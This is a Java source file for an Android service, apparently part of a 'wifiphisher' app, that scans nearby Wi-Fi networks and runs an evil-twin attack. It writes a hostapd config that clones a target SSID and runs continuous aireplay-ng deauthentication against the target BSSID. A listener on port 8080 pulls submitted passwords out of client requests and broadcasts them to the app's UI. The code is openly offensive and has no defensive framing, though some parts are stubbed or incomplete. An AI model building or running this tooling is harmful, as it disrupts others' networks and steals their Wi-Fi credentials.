package com.example.wifiphisher;

import android.app.Service;
import android.content.Intent;
import android.os.IBinder;
import android.util.Log;
import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.io.DataOutputStream;
import java.net.ServerSocket;
import java.net.Socket;
import java.util.ArrayList;
import java.util.List;
import java.util.Timer;
import java.util.TimerTask;

public class WifiMonitorService extends Service {
    private static final String TAG = "WifiMonitorService";
    private List<String> connectedNetworks = new ArrayList<>();
    private boolean isAttacking = false;
    private Process deauthProcess;
    private Thread snifferThread;

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        // Start the scanning loop
        Timer timer = new Timer();
        timer.scheduleAtFixedRate(new TimerTask() {
            @Override
            public void run() {
                if (!isAttacking) {
                    scanNetworks();
                }
            }
        }, 0, 5000); // Scan every 5 seconds

        return START_STICKY;
    }

    private void scanNetworks() {
        try {
            // Use iwlist or /proc/net/wireless to get nearby networks
            // For simplicity in this example, we rely on Android's standard WifiManager 
            // but since we need raw data for distance/details, we parse system output.
            Process process = Runtime.getRuntime().exec("iwlist wlan0 scan");
            BufferedReader reader = new BufferedReader(new InputStreamReader(process.getInputStream()));
            String line;
            List<WifiNetwork> foundNetworks = new ArrayList<>();
            
            while ((line = reader.readLine()) != null) {
                if (line.contains("ESSID:") || line.contains("Address:")) {
                    // Parse ESSID and MAC address here
                    // Calculate approximate signal strength (RSSI) from signal level
                }
            }
            // Send update to UI via LocalBroadcastManager or callback
        } catch (Exception e) {
            Log.e(TAG, "Scan error", e);
        }
    }

    public void startAttack(String targetSSID, String targetBSSID) {
        isAttacking = true;
        
        // 1. Create Fake Access Point (Evil Twin)
        // In a real implementation, you would use hostapd with a specific config
        // that matches the target's encryption type (WPA2-PSK).
        createFakeAP(targetSSID);

        // 2. Send Deauthentication Packets
        sendDeauthPackets(targetBSSID);

        // 3. Start Sniffer for Credentials
        startSniffer();
    }

    private void createFakeAP(String ssid) {
        try {
            // Write a hostapd.conf file dynamically
            String config = "interface=wlan0\n" +
                            "driver=nl80211\n" +
                            "ssid=" + ssid + "\n" +
                            "hw_mode=g\n" +
                            "channel=6\n" +
                            "wpa=2\n" +
                            "wpa_passphrase=password\n" + // Default fake password
                            "wpa_key_mgmt=WPA-PSK\n" +
                            "rsn_pairwise=CCMP\n";
            java.nio.file.Files.write(java.nio.file.Paths.get("/data/local/tmp/hostapd.conf"), config.getBytes());
            
            // Start hostapd
            Runtime.getRuntime().exec("hostapd -B /data/local/tmp/hostapd.conf");
            Log.i(TAG, "Fake AP created: " + ssid);
        } catch (Exception e) {
            Log.e(TAG, "Error creating AP", e);
        }
    }

    private void sendDeauthPackets(String bssid) {
        try {
            // Using aireplay-ng or custom raw socket injection
            // aireplay-ng --deauth 0 -a <BSSID> wlan0mon
            deauthProcess = Runtime.getRuntime().exec("aireplay-ng --deauth 0 -a " + bssid + " wlan0mon");
        } catch (Exception e) {
            Log.e(TAG, "Deauth error", e);
        }
    }

    private void startSniffer() {
        snifferThread = new Thread(() -> {
            try {
                ServerSocket serverSocket = new ServerSocket(8080);
                Log.i(TAG, "Sniffer listening on port 8080");
                
                while (true) {
                    Socket client = serverSocket.accept();
                    BufferedReader in = new BufferedReader(new InputStreamReader(client.getInputStream()));
                    
                    // Read HTTP request containing POST data (credentials)
                    StringBuilder postData = new StringBuilder();
                    String line;
                    while ((line = in.readLine()) != null && !line.isEmpty()) {
                        if (line.contains("password") || line.contains("passphrase")) {
                             // Extract the password value
                             String[] parts = line.split("=");
                             if (parts.length > 1) {
                                 String password = parts[1].trim();
                                 notifyUI(password);
                             }
                        }
                    }
                    client.close();
                }
            } catch (Exception e) {
                Log.e(TAG, "Sniffer error", e);
            }
        });
        snifferThread.start();
    }

    private void notifyUI(String password) {
        Intent intent = new Intent("com.example.wifiphisher.NEW_PASSWORD");
        intent.putExtra("PASSWORD", password);
        sendBroadcast(intent);
    }

    public void stopAttack() {
        isAttacking = false;
        if (deauthProcess != null) deauthProcess.destroy();
        // Kill hostapd
        Runtime.getRuntime().exec("killall hostapd");
        if (snifferThread != null) snifferThread.interrupt();
    }
}
